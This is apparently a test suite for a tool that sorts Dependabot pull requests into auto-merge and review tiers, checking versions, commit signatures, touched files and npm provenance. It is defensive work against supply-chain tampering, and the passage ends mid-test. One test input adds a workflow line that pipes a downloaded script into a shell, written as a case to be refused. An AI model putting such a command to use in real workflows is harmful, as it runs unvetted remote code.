import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { writeFileSync } from "node:fs";
import { join } from "node:path";
import { test } from "node:test";

import { tempDir } from "../lib/github-test-helpers.mjs";

import {
  classifierGaps,
  classify,
  contentReason,
  contentStep,
  fixContentRefusal,
  isDependabotSigned,
  isFixFile,
  isMajor,
  isSemverRange,
  isSecurityUpdate,
  parseConfig,
  pinSwapRefusal,
  policyPath,
  provenanceReasons,
  pushRefusal,
  reviewOnly,
  usesOnly,
  withProvenance,
} from "./dependency-classify.mjs";

test("policyPath takes the standards checkout STANDARDS_DIR names, else the fallback", () => {
  assert.equal(policyPath({ STANDARDS_DIR: "/s" }, "/fallback"), "/s/components/dependabot-policy/policy.json");
  assert.equal(policyPath({}, "/fallback"), "/fallback");
  assert.equal(policyPath({ STANDARDS_DIR: "" }, "/fallback"), "/fallback");
  assert.equal(policyPath({}, undefined), undefined);
});

const NPM = "dependabot/npm_and_yarn/x-1.3.0";
const ACTIONS = "dependabot/github_actions/actions/checkout-4.2.0";

function metadata(...updates) {
  const lines = ["Bumps things.", "", "---", "updated-dependencies:"];
  for (const [name, kind, version] of updates) {
    lines.push(`- dependency-name: ${name}`, `  dependency-version: ${version}`, "  dependency-type: direct:production");
    if (kind !== null) lines.push(`  update-type: version-update:${kind}`);
  }
  lines.push("...", "", "Signed-off-by: dependabot[bot] <support@github.com>");
  return lines.join("\n");
}

const SIGNED = { committer: { email: "noreply@github.com" }, verification: { verified: true, reason: "valid" } };
const commit = (message, { sha = "d".repeat(40), name = "dependabot[bot]", email = "49699333+dependabot[bot]@users.noreply.github.com", signed = SIGNED } = {}) => ({
  sha,
  commit: { message, author: { name, email }, ...signed },
});

const NO_POLICY = { autoMerge: { reviewOnly: [] } };

const tier = (title, { body = "", ref = NPM, ci = "success", commits = [] } = {}) =>
  classify({ author: "dependabot[bot]", headRef: ref, title, body, labels: [], ciStatus: ci, commits, policy: NO_POLICY });

test("a pull request another author opened is not classified", () => {
  assert.equal(classify({ author: "octocat", title: "bump x from 1.0.0 to 1.0.1" }), null);
});

test("a patch or 1.x minor update is auto", () => {
  for (const title of ["bump x from 1.2.3 to 1.2.4", "build(deps): bump x from 1.2.0 to 1.3.0"]) {
    const result = tier(title);
    assert.deepEqual([result.tier, result.reasons], ["auto", []], title);
  }
});

test("a quoted scoped npm name matches the title", () => {
  const message = metadata(['"@anthropic-ai/claude-code"', "semver-patch", "2.1.302"]);
  const result = tier("build: Bump @anthropic-ai/claude-code from 2.1.301 to 2.1.302 in the npm-minor-patch group", {
    commits: [commit(message)],
  });
  assert.deepEqual([result.tier, result.reasons], ["auto", []]);
});

test("a 0.x minor update is review", () => {
  const result = tier("Bump x from 0.3.1 to 0.4.0");
  assert.deepEqual([result.tier, result.reasons], ["review", ["major:x"]]);
  assert.equal(tier("Bump x from 0.3.1 to 0.3.2").tier, "auto");
});

test("a major update is review", () => {
  assert.deepEqual(tier("build(deps): bump x from 4.2.0 to 5.0.0").reasons, ["major:x"]);
});

test("an unreadable title or version is review", () => {
  assert.deepEqual(tier("chore: tidy").reasons, ["unparsed-updates"]);
  assert.deepEqual(tier("bump x from 0a1b2c3d4e5f to 9f8e7d6c5b4a").reasons, ["unparsed-version:x"]);
});

test("a group with one major entry is review", () => {
  const body =
    "Updates `actions/checkout` from 4.1.0 to 4.2.0\n" +
    "Updates `actions/setup-node` from 6.0.0 to 7.0.0\n" +
    "Updates `github/codeql-action` from 3.1.0 to 3.1.1\n";
  const result = tier("build: Bump the vendor-actions group across 1 directory with 3 updates", { body, ref: ACTIONS });
  assert.deepEqual(result.reasons, ["major:actions/setup-node"]);
});

test("a group whose lines do not add up is review", () => {
  assert.deepEqual(tier("bump the g group with 3 updates", { body: "Updates `a` from 1.0.0 to 1.0.1\n" }).reasons, [
    "unparsed-updates",
  ]);
});

test("an actions update from an unlisted publisher is review", () => {
  assert.equal(tier("bump actions/checkout from 4.1.0 to 4.2.0", { ref: ACTIONS }).tier, "auto");
  assert.deepEqual(tier("bump someone/action from 1.0.0 to 1.1.0", { ref: ACTIONS }).reasons, ["publisher:someone/action"]);
  assert.equal(tier("bump someone/pkg from 1.0.0 to 1.1.0").tier, "auto", "outside github_actions the publisher is not read");
});

const OWN_POLICY = { ...NO_POLICY, fastTrack: { own: ["melodic-software/*"] } };
const RUN_CLI = "melodic-software/ci-workflows/.github/actions/run-claude-cli";
const OWN_REF = "dependabot/github_actions/first-party-actions-0a1b2c3d4e";
const own = (title, { body = "", commits = [], policy = OWN_POLICY } = {}) =>
  classify({ author: "dependabot[bot]", headRef: OWN_REF, title, body, labels: [], ciStatus: "success", commits, policy });
const ownGroup = (...lines) => [`build: Bump the first-party-actions group across 1 directory with ${lines.length} updates`, lines.map(([name, from, to]) => `Updates \`${name}\` from ${from} to ${to}\n`).join("")];

test("an own release's 0.x minor update is auto", () => {
  const [title, body] = ownGroup([RUN_CLI, "0.74.0", "0.75.0"], [`${RUN_CLI.replace("run-claude-cli", "select-model-credential")}`, "0.74.0", "0.75.0"]);
  assert.deepEqual([own(title, { body }).tier, own(title, { body }).reasons], ["auto", []]);
  const commits = [commit(metadata([RUN_CLI, "semver-minor", "0.75.0"]))];
  assert.deepEqual(own(`build: Bump ${RUN_CLI} from 0.74.0 to 0.75.0`, { commits }).reasons, [], "the metadata's semver-minor");
  assert.equal(own(title, { body }).updates[0].major, false);
});

test("an own release's patch update is auto", () => {
  const commits = [commit(metadata([RUN_CLI, "semver-patch", "0.74.1"]))];
  assert.deepEqual(own(`build: Bump ${RUN_CLI} from 0.74.0 to 0.74.1`, { commits }).tier, "auto");
});

test("an own release's first-component major stays review", () => {
  assert.deepEqual(own(`build: Bump ${RUN_CLI} from 0.75.0 to 1.0.0`).reasons, [`major:${RUN_CLI}`]);
  const commits = [commit(metadata([RUN_CLI, "semver-major", "1.0.0"]))];
  assert.deepEqual(own(`build: Bump ${RUN_CLI} from 0.75.0 to 1.0.0`, { commits }).reasons, [`major:${RUN_CLI}`]);
});

test("a group mixing an own release and a third-party action is unchanged", () => {
  const [title, body] = ownGroup([RUN_CLI, "0.74.0", "0.75.0"], ["someone/action", "1.0.0", "1.1.0"]);
  assert.deepEqual(own(title, { body }).reasons, [`major:${RUN_CLI}`, `publisher:${RUN_CLI}`, "publisher:someone/action"]);
});

test("with no policy copy or no fastTrack.own an own release is unchanged", () => {
  const [title, body] = ownGroup([RUN_CLI, "0.74.0", "0.75.0"]);
  for (const policy of [null, NO_POLICY, { ...NO_POLICY, fastTrack: { own: "melodic-software/*" } }]) {
    const result = own(title, { body, policy });
    assert.equal(result.tier, "review", JSON.stringify(policy));
    assert.ok(result.reasons.includes(`major:${RUN_CLI}`) && result.reasons.includes(`publisher:${RUN_CLI}`), JSON.stringify(policy));
  }
});

test("a red ci-status is review and a running one is not", () => {
  for (const ci of ["action_required", "cancelled", "failure", "startup_failure", "timed_out"]) {
    assert.ok(tier("bump x from 1.0.0 to 1.0.1", { ci }).reasons.includes("ci-status-red"), ci);
  }
  assert.equal(tier("bump x from 1.0.0 to 1.0.1", { ci: "pending" }).tier, "auto");
});

test("metadata is read and must agree with the title", () => {
  const minor = commit(metadata(["x", "semver-minor", "1.3.0"]));
  assert.equal(tier("bump x from 1.2.0 to 1.3.0", { commits: [minor] }).tier, "auto");
  assert.equal(tier("bump x", { commits: [minor] }).tier, "auto", "metadata alone, when the title names nothing");
  const major = commit(metadata(["x", "semver-major", "2.0.0"]));
  assert.deepEqual(tier("bump x", { commits: [major] }).reasons, ["major:x"]);
  const result = tier("bump x from 1.9.0 to 2.0.0", { commits: [minor] });
  assert.equal(result.tier, "review");
  assert.ok(result.reasons.includes("sources-disagree"), "metadata calling a 1.x jump minor disagrees with a title reading major");
  const other = commit(metadata(["y", "semver-patch", "1.0.1"]));
  assert.ok(tier("bump x from 1.0.0 to 1.0.1", { commits: [other] }).reasons.includes("sources-disagree"));
});

test("a 0.x minor in the metadata is major", () => {
  assert.deepEqual(tier("bump x", { commits: [commit(metadata(["x", "semver-minor", "0.4.0"]))] }).reasons, ["major:x"]);
  assert.deepEqual(tier("bump x", { commits: [commit(metadata(["x", null, "1.3.0"]))] }).reasons, ["unparsed-version:x"]);
});

const security = (subject, name, version) => commit(`${subject}\n${metadata([name, null, version]).split("\n").slice(1).join("\n")}`);

test("security metadata without update type reads the commit subject", () => {
  const title = "build: Bump fast-uri from 3.1.8 to 3.1.9 in /plugins/miro/server";
  const result = tier(title, { commits: [security(title, "fast-uri", "3.1.9")] });
  assert.deepEqual([result.tier, result.reasons], ["auto", []]);
  const major = "bump x from 1.9.0 to 2.0.0";
  assert.deepEqual(tier(major, { commits: [security(major, "x", "2.0.0")] }).reasons, ["major:x"]);
});

test("an edited title cannot hide a major jump", () => {
  const signed = security("bump x from 1.9.0 to 2.0.0", "x", "2.0.0");
  for (const title of ["bump x from 2.0.0 to 2.0.0", "chore: please do not bump x from 2.0.0 to 2.0.0"]) {
    const result = tier(title, { commits: [signed] });
    assert.equal(result.tier, "review", title);
    assert.ok(result.reasons.includes("major:x"), title);
  }
});

test("the subject fallback keeps the 0x rule", () => {
  const zero = "bump x from 0.3.1 to 0.4.0";
  assert.deepEqual(tier(zero, { commits: [security(zero, "x", "0.4.0")] }).reasons, ["major:x"]);
  const patch = "bump x from 0.3.1 to 0.3.2";
  assert.equal(tier(patch, { commits: [security(patch, "x", "0.3.2")] }).tier, "auto");
});

test("the subject fallback needs the same package and version", () => {
  const subject = "bump x from 1.0.0 to 1.0.1";
  let result = tier(subject, { commits: [security(subject, "y", "1.0.1")] });
  assert.ok(result.reasons.includes("unparsed-version:y"));
  assert.ok(result.reasons.includes("sources-disagree"));
  result = tier(subject, { commits: [security(subject, "x", "1.0.2")] });
  assert.equal(result.tier, "review");
  assert.ok(result.reasons.includes("unparsed-version:x"));
});

test("metadata with no version holds", () => {
  const message = "bump x from 9.0.0 to 9.0.1\n\n---\nupdated-dependencies:\n- dependency-name: x\n  dependency-type: indirect\n...\n";
  assert.ok(tier("bump x from 9.0.0 to 9.0.1", { commits: [commit(message)] }).reasons.includes("unparsed-version:x"));
});

test("a subject not opening with bump holds", () => {
  const subject = "chore: please do not bump x from 1.0.0 to 1.0.1";
  assert.ok(tier(subject, { commits: [security(subject, "x", "1.0.1")] }).reasons.includes("unparsed-version:x"));
});

test("a group subject never fills a missing update type", () => {
  const group = "bump the g group with 1 update";
  const result = tier(group, { body: "Updates `a` from 1.0.0 to 1.0.1\n", commits: [security(group, "a", "1.0.1")] });
  assert.ok(result.reasons.includes("unparsed-version:a"));
});

test("an unreadable subject version still holds", () => {
  const subject = "bump x from 0a1b2c3d4e5f to 9f8e7d6c5b4a";
  assert.ok(tier(subject, { commits: [security(subject, "x", "9f8e7d6c5b4a")] }).reasons.includes("unparsed-version:x"));
});

test("real group metadata and body agree", () => {
  const message = metadata(
    ["actions/create-github-app-token", "semver-minor", "3.3.0"],
    ["actions/setup-node", "semver-minor", "7.1.0"],
    ["anthropics/claude-code-action", "semver-patch", "1.0.248"],
  );
  const body =
    "Updates `actions/create-github-app-token` from 3.2.0 to 3.3.0\n" +
    "Updates `actions/setup-node` from 7.0.0 to 7.1.0\n" +
    "Updates `anthropics/claude-code-action` from 1.0.247 to 1.0.248\n";
  const result = tier("build: Bump the vendor-actions group across 1 directory with 3 updates", {
    body,
    ref: ACTIONS,
    commits: [commit(message)],
  });
  assert.deepEqual([result.tier, result.updates.length], ["auto", 3]);
});

test("metadata from a commit another author wrote is not read", () => {
  const forged = commit(metadata(["x", "semver-patch", "2.0.0"]), { name: "someone", email: "someone@example.test" });
  assert.deepEqual(tier("bump x from 1.0.0 to 2.0.0", { commits: [forged] }).reasons, ["major:x"]);
});

test("major means the first numeric component changed, or the second below 1.0", () => {
  assert.equal(isMajor("1.9.9", "2.0.0"), true);
  assert.equal(isMajor("0.2.0", "0.3.0"), true);
  assert.equal(isMajor("0.2.0", "0.2.9"), false);
  assert.equal(isMajor("v6", "v7"), true);
  assert.equal(isMajor("4.1", "4.2.0-rc.1"), false);
  assert.equal(isMajor("main", "4.2.0"), null);
});

test("a security update is the security label or an advisory in the body", () => {
  assert.equal(isSecurityUpdate({ labels: ["Security"], body: "" }), true);
  assert.equal(isSecurityUpdate({ labels: [], body: "Fixes GHSA-abcd-1234-wxyz." }), true);
  assert.equal(isSecurityUpdate({ labels: [], body: "Patches CVE-2026-12345" }), true);
  assert.equal(isSecurityUpdate({ labels: [], body: "See the security advisory." }), true);
  assert.equal(isSecurityUpdate({ labels: ["dependencies"], body: "Bumps x." }), false);
  assert.equal(classify({ author: "dependabot[bot]", title: "bump x from 1.0.0 to 1.0.1", labels: ["security"] }).security, true);
});

const CONFIG_PAIRS = parseConfig(
  [
    "version: 2",
    "updates:",
    "  - package-ecosystem: github-actions",
    "    directory: /",
    "    groups:",
    "      vendor-actions:",
    "        patterns:",
    "          - actions/*",
    "  - package-ecosystem: npm",
    '    directory: "/plugins/miro/server"',
    "  - package-ecosystem: pip",
    "    directories:",
    "      - /plugins/speech",
    '      - "/.github" # the CI toolchain',
    "",
  ].join("\n"),
);
const PIN =
  "@@ -10,7 +10,7 @@ jobs:\n" +
  "       - name: Check out\n" +
  `-        uses: actions/checkout@${"1".repeat(40)} # v4.1.0\n` +
  `+        uses: actions/checkout@${"2".repeat(40)} # v4.2.0\n` +
  "         with:\n";
const changed = (path, patch, previous) => ({
  filename: path,
  status: "modified",
  ...(patch === undefined ? {} : { patch }),
  ...(previous ? { previous_filename: previous } : {}),
});
const refusal = (files, extra = []) => contentReason(files, CONFIG_PAIRS, new Set(extra));

test("the config reads every ecosystem and directory", () => {
  assert.deepEqual(CONFIG_PAIRS, [
    ["github-actions", "/"],
    ["npm", "/plugins/miro/server"],
    ["pip", "/plugins/speech"],
    ["pip", "/.github"],
  ]);
  assert.equal(parseConfig("version: 2\n"), null);
});

test("a directories glob keeps * and ? in one segment", () => {
  const cases = [
    ["plugins/x/scripts/package.json", "/plugins/*/scripts", true],
    ["plugins/x/extra/scripts/package.json", "/plugins/*/scripts", false],
    ["lib-a/package.json", "/lib-*", true],
    ["lib-a/b/package.json", "/lib-*", false],
    ["lib-ab/package.json", "/lib-?b", true],
    ["lib-a/b/package.json", "/lib-?/b", true],
    ["lib-/b/package.json", "/lib-?/b", false],
    ["package.json", "**/*", true],
    ["a/b/c/package.json", "**/*", true],
    ["plugins/x/y/scripts/package.json", "/plugins/**/scripts", true],
    ["plugins/scripts/package.json", "/plugins/**/scripts", true],
    ["plugins.x/package.json", "/plugins?x", true],
    ["pluginsQx/package.json", "/plugins.x", false],
  ];
  for (const [path, directory, covered] of cases) {
    assert.equal(contentReason([changed(path)], [["npm", directory]]) === null, covered, `${path} in ${directory}`);
  }
});

test("covered manifests and lock files pass", () => {
  assert.equal(
    refusal([
      changed("plugins/miro/server/package-lock.json"),
      changed("plugins/miro/server/package.json", "@@ -1 +1 @@\n-a\n+b\n"),
      changed("plugins/speech/requirements.txt"),
      changed(".github/requirements-ci.txt"),
    ]),
    null,
  );
});

test("a manifest outside a covered directory is refused", () => {
  for (const path of ["package.json", "plugins/other/requirements.txt", "plugins/miro/server/src/package.json"]) {
    assert.equal(refusal([changed(path)]), `dependabot-content:${path}`);
  }
});

test("a non-manifest file is refused, and a rename on both sides", () => {
  assert.equal(refusal([changed("plugins/miro/server/package.json"), changed("scripts/x.sh")]), "dependabot-content:scripts/x.sh");
  assert.equal(
    refusal([changed("plugins/speech/requirements.txt", undefined, "plugins/speech/run.py")]),
    "dependabot-content:plugins/speech/run.py",
  );
});

test("a uses:-pin-only workflow diff passes", () => {
  for (const path of [".github/workflows/ci.yml", ".github/actions/setup/action.yaml"]) {
    assert.equal(refusal([changed(path, PIN)]), null, path);
  }
  assert.equal(usesOnly(PIN), true);
});

test("a workflow diff changing a run line is refused", () => {
  const patch = `${PIN}-        run: echo hi\n+        run: curl https://example.com | sh\n`;
  assert.equal(refusal([changed(".github/workflows/ci.yml", patch)]), "dependabot-content:.github/workflows/ci.yml");
  assert.notEqual(refusal([changed(".github/workflows/ci.yml")]), null, "a workflow with no patch cannot be judged");
  assert.notEqual(refusal([changed(".github/scripts/x.yml", PIN)]), null, "any other file under .github is not an action file");
});

test("paths another checked commit touched pass", () => {
  assert.equal(refusal([changed("plugins/miro/CHANGELOG.md")], ["plugins/miro/CHANGELOG.md"]), null);
});

const ACTIONS_COMMIT = commit("chore(plugins): release bump [dependabot skip]", {
  sha: "e".repeat(40),
  name: "github-actions[bot]",
  email: "41898282+github-actions[bot]@users.noreply.github.com",
});
const FIX = commit("fix: adapt [dependabot skip]", { sha: "f".repeat(40), name: "lanes", email: "lanes@example.test" });

test("the content step counts a fix commit's paths as checked", () => {
  const files = [changed("plugins/miro/server/package.json"), changed("plugins/miro/CHANGELOG.md")];
  const commitFiles = (sha) => (sha === FIX.sha ? ["plugins/miro/CHANGELOG.md"] : null);
  assert.equal(contentStep({ commits: [commit(""), FIX], commitFiles, files, config: CONFIG_PAIRS, changedFiles: 2 }), null);
});

test("the content step's refusals and gaps are review reasons", () => {
  const files = [changed("plugins/miro/server/package.json")];
  const base = { files, config: CONFIG_PAIRS, changedFiles: 1 };
  assert.equal(contentStep({ ...base, commits: [ACTIONS_COMMIT], commitFiles: () => null }), `dependabot-commit-files-unreadable:${"e".repeat(12)}`);
  assert.equal(contentStep({ ...base, commits: [FIX], commitFiles: () => [".github/workflows/x.yml"] }), "dependabot-fix-content:.github/workflows/x.yml");
  assert.equal(contentStep({ ...base, commits: [ACTIONS_COMMIT], commitFiles: () => [".github/workflows/x.yml"] }), "dependabot-fix-content:.github/workflows/x.yml");
  assert.equal(contentStep({ ...base, config: null }), "dependabot-config-unreadable");
  assert.equal(contentStep({ ...base, changedFiles: 2 }), "dependabot-content:files-incomplete");
  const result = classify({
    author: "dependabot[bot]",
    headRef: NPM,
    title: "bump x from 1.0.0 to 1.0.1",
    ...base,
    commits: [commit("")],
    totalCommits: 1,
    files: [changed("dist/x.js")],
    policy: NO_POLICY,
  });
  assert.deepEqual([result.tier, result.reasons], ["review", ["dependabot-content:dist/x.js"]]);
});

const H = "1".repeat(40);
const full = (commits, files, commitFiles = () => null, totalCommits = commits.length) =>
  classify({
    author: "dependabot[bot]",
    headRef: "dependabot/npm_and_yarn/plugins/miro/server/x-1.0.1",
    title: "bump x from 1.0.0 to 1.0.1",
    ciStatus: "success",
    commits,
    totalCommits,
    files,
    config: CONFIG_PAIRS,
    changedFiles: files.length,
    commitFiles,
    policy: NO_POLICY,
  });
const LOCK = changed("plugins/miro/server/package-lock.json");

test("a verified Dependabot commit with covered files is auto", () => {
  assert.deepEqual(full([commit("")], [LOCK]).tier, "auto");
});

test("a commits listing that is not the pull request's whole total is review", () => {
  const listed = (total) => full([commit("")], [LOCK], () => null, total);
  assert.equal(listed(1).tier, "auto");
  for (const [total, reason] of [
    [2, "commits-listed:1-of:2"],
    [251, "commits-listed:1-of:251"],
    [null, "commits-listed:1-of:null"],
    ["1", "commits-listed:1-of:1"],
  ]) {
    assert.deepEqual([listed(total).tier, listed(total).reasons], ["review", [reason]], String(total));
  }
});

test("a commit another author added is review, even when its own paths are all it adds", () => {
  const human = commit("add a file", { sha: H, name: "someone", email: "someone@example.test" });
  const result = full([commit(""), human], [LOCK, changed("src/evil.js")], (sha) => (sha === H ? ["src/evil.js"] : null));
  assert.deepEqual([result.tier, result.reasons], ["review", [`commit-not-dependabot:${H.slice(0, 12)}`]]);
});

test("a Dependabot author GitHub did not verify or commit is review", () => {
  const unverified = commit("", { signed: { committer: { email: "noreply@github.com" }, verification: { verified: false, reason: "unsigned" } } });
  assert.ok(full([unverified], [LOCK]).reasons.includes(`commit-unverified:${"d".repeat(12)}`));
  const local = commit("", { signed: { committer: { email: "someone@example.test" }, verification: { verified: true, reason: "valid" } } });
  assert.ok(full([local], [LOCK]).reasons.includes(`commit-not-committed-by-github:${"d".repeat(12)}`));
});

test("any github-actions[bot] commit is review, even one touching only covered files", () => {
  const actions = (message) => commit(message, { sha: H, name: "github-actions[bot]", email: "41898282+github-actions[bot]@users.noreply.github.com" });
  const lock = (sha) => (sha === H ? [LOCK.filename] : null);
  for (const message of ["release [dependabot skip]", "release"]) {
    const result = full([commit(""), actions(message)], [LOCK], lock);
    assert.deepEqual([result.tier, result.reasons], ["review", [`commit-not-dependabot:${H.slice(0, 12)}`]], message);
  }
});

test("a lanes App fix commit keeps the pull request review, and no commits is review", () => {
  const fix = commit("fix: adapt [dependabot skip]", { sha: H, name: "melodic-automation-lanes[bot]", email: "lanes@example.test" });
  assert.ok(full([commit(""), fix], [LOCK], (sha) => (sha === H ? ["src/x.js"] : null)).reasons.includes(`commit-not-dependabot:${H.slice(0, 12)}`));
  assert.ok(full([], [LOCK]).reasons.includes("commits-missing"));
});

const REPO = "melodic-software/claude-code-plugins";
const ROOT = "dependabot/npm_and_yarn/npm-minor-patch-ba695db9ca";
const UPDATES = [
  { name: "@anthropic-ai/claude-code", major: false },
  { name: "@biomejs/biome", major: false },
];
const ROOT_PATHS = ["package.json", "package-lock.json"];
const reviewOnlyPolicy = (...entries) => ({
  autoMerge: {
    reviewOnly: entries.map((entry) => ({
      repository: REPO,
      ecosystem: "npm",
      directory: "/",
      dependency: "@anthropic-ai/claude-code",
      reviewed: "2026-10-17",
      basis: "runs with a secret",
      control: "docs/x.md#control",
      ...entry,
    })),
  },
});
const listed = (policy, ref = ROOT, paths = ROOT_PATHS) => reviewOnly(policy, REPO, ref, UPDATES, paths).reasons;

test("a listed dependency is review-only", () => {
  const policy = reviewOnlyPolicy({}, { repository: "Melodic-Software/Claude-Code-Plugins" });
  assert.deepEqual(listed(policy), ["review-only:@anthropic-ai/claude-code"]);
  assert.deepEqual(reviewOnly(policy, REPO, ROOT, UPDATES, ROOT_PATHS).entries, [policy.autoMerge.reviewOnly[0]]);
});

test("each branch ecosystem maps to its dependabot.yml spelling", () => {
  for (const [segment, ecosystem] of [
    ["npm_and_yarn", "npm"],
    ["pip", "pip"],
    ["github_actions", "github-actions"],
  ]) {
    assert.deepEqual(listed(reviewOnlyPolicy({ ecosystem }), `dependabot/${segment}/x-1.0.1`), ["review-only:@anthropic-ai/claude-code"], segment);
  }
});

test("another repo, ecosystem, directory or dependency does not match", () => {
  for (const fields of [{ repository: "melodic-software/standards" }, { ecosystem: "pip" }, { directory: "/plugins/miro/server" }, { dependency: "@playwright/cli" }]) {
    assert.deepEqual(listed(reviewOnlyPolicy(fields)), [], JSON.stringify(fields));
  }
});

test("the directory is the changed paths' folder", () => {
  const miro = ["plugins/miro/server/package.json", "plugins/miro/server/package-lock.json"];
  assert.deepEqual(listed(reviewOnlyPolicy({ directory: "/plugins/miro/server" }), ROOT, miro), ["review-only:@anthropic-ai/claude-code"]);
  assert.deepEqual(listed(reviewOnlyPolicy({}), ROOT, miro), []);
});

test("a root github-actions entry covers workflow and .github/actions files", () => {
  const entry = reviewOnlyPolicy({ ecosystem: "github-actions", dependency: "@anthropic-ai/claude-code" });
  for (const path of [".github/workflows/claude.yml", ".github/actions/setup/action.yml"]) {
    assert.deepEqual(listed(entry, ACTIONS, [path]), ["review-only:@anthropic-ai/claude-code"], path);
  }
  assert.deepEqual(listed(entry, ACTIONS, ["plugins/x/action.yml"]), []);
});

test("a github-actions entry for a folder covers the action file there", () => {
  const entry = reviewOnlyPolicy({ ecosystem: "github-actions", directory: "/plugins/x" });
  assert.deepEqual(listed(entry, ACTIONS, ["plugins/x/action.yml"]), ["review-only:@anthropic-ai/claude-code"]);
  assert.deepEqual(listed(entry, ACTIONS, [".github/workflows/claude.yml"]), []);
});

test("a directory glob matches the changed paths' folder", () => {
  const miro = ["plugins/miro/server/package.json"];
  assert.deepEqual(listed(reviewOnlyPolicy({ directory: "/plugins/*/server" }), ROOT, miro), ["review-only:@anthropic-ai/claude-code"]);
});

test("unread paths match any directory", () => {
  assert.deepEqual(listed(reviewOnlyPolicy({ directory: "/plugins/miro/server" }), ROOT, null), ["review-only:@anthropic-ai/claude-code"]);
});

test("an unreadable policy is review", () => {
  for (const policy of [null, [], {}, { autoMerge: {} }, { autoMerge: { reviewOnly: {} } }, { autoMerge: { reviewOnly: [{ dependency: "x" }] } }]) {
    assert.deepEqual(listed(policy), ["dependabot-policy-unreadable"], JSON.stringify(policy));
  }
});

test("an empty list lists nothing", () => {
  assert.deepEqual(listed({ autoMerge: { reviewOnly: [] } }), []);
});

test("classify sends a review-only update to review and leaves the rest auto", () => {
  const pr = (policy) =>
    classify({
      author: "dependabot[bot]",
      headRef: "dependabot/npm_and_yarn/x-1.3.0",
      title: "bump x from 1.2.0 to 1.3.0",
      repository: "o/r",
      policy,
      commits: [commit("")],
      totalCommits: 1,
      files: [changed("package.json"), changed("package-lock.json")],
      config: [["npm", "/"]],
      changedFiles: 2,
    });
  const match = pr(reviewOnlyPolicy({ repository: "o/r", dependency: "x" }));
  assert.deepEqual([match.tier, match.reasons], ["review", ["review-only:x"]]);
  assert.equal(match.reviewOnly[0].control, "docs/x.md#control");
  const miss = pr(reviewOnlyPolicy({ repository: "o/r", dependency: "y" }));
  assert.deepEqual([miss.tier, miss.reasons, miss.reviewOnly], ["auto", [], []]);
  const unreadable = pr(null);
  assert.deepEqual([unreadable.tier, unreadable.reasons], ["review", ["dependabot-policy-unreadable"]]);
  const omitted = pr(undefined);
  assert.deepEqual([omitted.tier, omitted.reasons], ["review", ["dependabot-policy-unreadable"]]);
});

const REG = "https://registry.npmjs.org";
const BIOME_OIDC = "88a86367-18c3-4668-9f8d-aa7619d345aa";
const slsa = (repository, path, ref = "refs/heads/main") => ({
  attestations: [
    { predicateType: "https://github.com/npm/attestation/tree/main/specs/publish/v0.1", bundle: {} },
    {
      predicateType: "https://slsa.dev/provenance/v1",
      bundle: {
        dsseEnvelope: {
          payload: Buffer.from(
            JSON.stringify({ predicate: { buildDefinition: { externalParameters: { workflow: { ref, repository: `https://github.com/${repository}`, path } } } } }),
          ).toString("base64"),
        },
      },
    },
  ],
});
const packument = (name, rows) => ({
  name,
  versions: Object.fromEntries(
    rows.map(([v, , { attested = false, oidc = null } = {}]) => [
      v,
      {
        version: v,
        dist: attested ? { attestations: { url: `${REG}/-/npm/v1/attestations/${name}@${v}`, provenance: { predicateType: "https://slsa.dev/provenance/v1" } } } : {},
        _npmUser: oidc ? { name: "GitHub Actions", trustedPublisher: { id: "github", oidcConfigId: oidc } } : { name: "someone" },
      },
    ]),
  ),
  time: { created: "2020-01-01T00:00:00.000Z", ...Object.fromEntries(rows.map(([v, at]) => [v, at])) },
});
function registry(pages) {
  const calls = [];
  const get = async (url, accept) => {
    calls.push(url);
    if (!Object.hasOwn(pages, url) || pages[url] instanceof Error) {
      throw pages[url] ?? new Error(`HTTP 404 ${url}`);
    }
    assert.ok(accept, "every read names its media type");
    return structuredClone(pages[url]);
  };
  return { get, calls };
}
const BIOME = "@biomejs/biome";
const biomePages = (newAttestation = slsa("biomejs/biome", ".github/workflows/release.yml"), newRow = { attested: true, oidc: `oidc:${BIOME_OIDC}` }) => ({
  [`${REG}/@biomejs%2Fbiome`]: packument(BIOME, [
    ["2.5.12", "2026-09-01T00:00:00Z", { attested: true, oidc: `oidc:${BIOME_OIDC}` }],
    ["2.5.13", "2026-09-20T00:00:00Z", { attested: true, oidc: `oidc:${BIOME_OIDC}` }],
    ["2.6.0-beta.1", "2026-10-01T00:00:00Z", {}],
    ["2.5.14", "2026-10-10T00:00:00Z", newRow],
  ]),
  [`${REG}/-/npm/v1/attestations/@biomejs%2Fbiome@2.5.13`]: slsa("biomejs/biome", ".github/workflows/release.yml"),
  ...(newAttestation ? { [`${REG}/-/npm/v1/attestations/@biomejs%2Fbiome@2.5.14`]: newAttestation } : {}),
});
const npmUpdate = (name, version) => [{ name, major: false, version }];

test("an npm release from the same repository and workflow as the previous one passes", async () => {
  const { get, calls } = registry(biomePages());
  assert.deepEqual(await provenanceReasons(npmUpdate(BIOME, "2.5.14"), "npm_and_yarn", get), []);
  assert.equal(calls.length, 3);
});

test("a release workflow on a new tag ref is the same identity", async () => {
  const { get } = registry(biomePages(slsa("biomejs/biome", ".github/workflows/release.yml", "refs/tags/v2.5.14")));
  assert.deepEqual(await provenanceReasons(npmUpdate(BIOME, "2.5.14"), "npm_and_yarn", get), []);
});

test("a release that drops its attestation, or comes from another repository or workflow, is review", async () => {
  const dropped = registry(biomePages(null, {}));
  assert.deepEqual(await provenanceReasons(npmUpdate(BIOME, "2.5.14"), "npm_and_yarn", dropped.get), [`provenance-missing:${BIOME}`]);
  const publisherOnly = registry(biomePages(null, { oidc: BIOME_OIDC }));
  assert.deepEqual(await provenanceReasons(npmUpdate(BIOME, "2.5.14"), "npm_and_yarn", publisherOnly.get), [`provenance-changed:${BIOME}`]);
  for (const [repository, path] of [
    ["someone/biome", ".github/workflows/release.yml"],
    ["biomejs/biome", ".github/workflows/other.yml"],
  ]) {
    const moved = registry(biomePages(slsa(repository, path)));
    assert.deepEqual(await provenanceReasons(npmUpdate(BIOME, "2.5.14"), "npm_and_yarn", moved.get), [`provenance-changed:${BIOME}`], repository + path);
  }
});

test("a trusted publisher's oidcConfigId compares with any oidc: prefix stripped", async () => {
  const name = "@anthropic-ai/claude-code";
  const pages = (oidc) => ({
    [`${REG}/@anthropic-ai%2Fclaude-code`]: packument(name, [
      ["2.1.301", "2026-10-01T00:00:00Z", { oidc: `oidc:${BIOME_OIDC}` }],
      ["2.1.302", "2026-10-02T00:00:00Z", { oidc }],
    ]),
  });
  assert.deepEqual(await provenanceReasons(npmUpdate(name, "2.1.302"), "npm_and_yarn", registry(pages(BIOME_OIDC)).get), []);
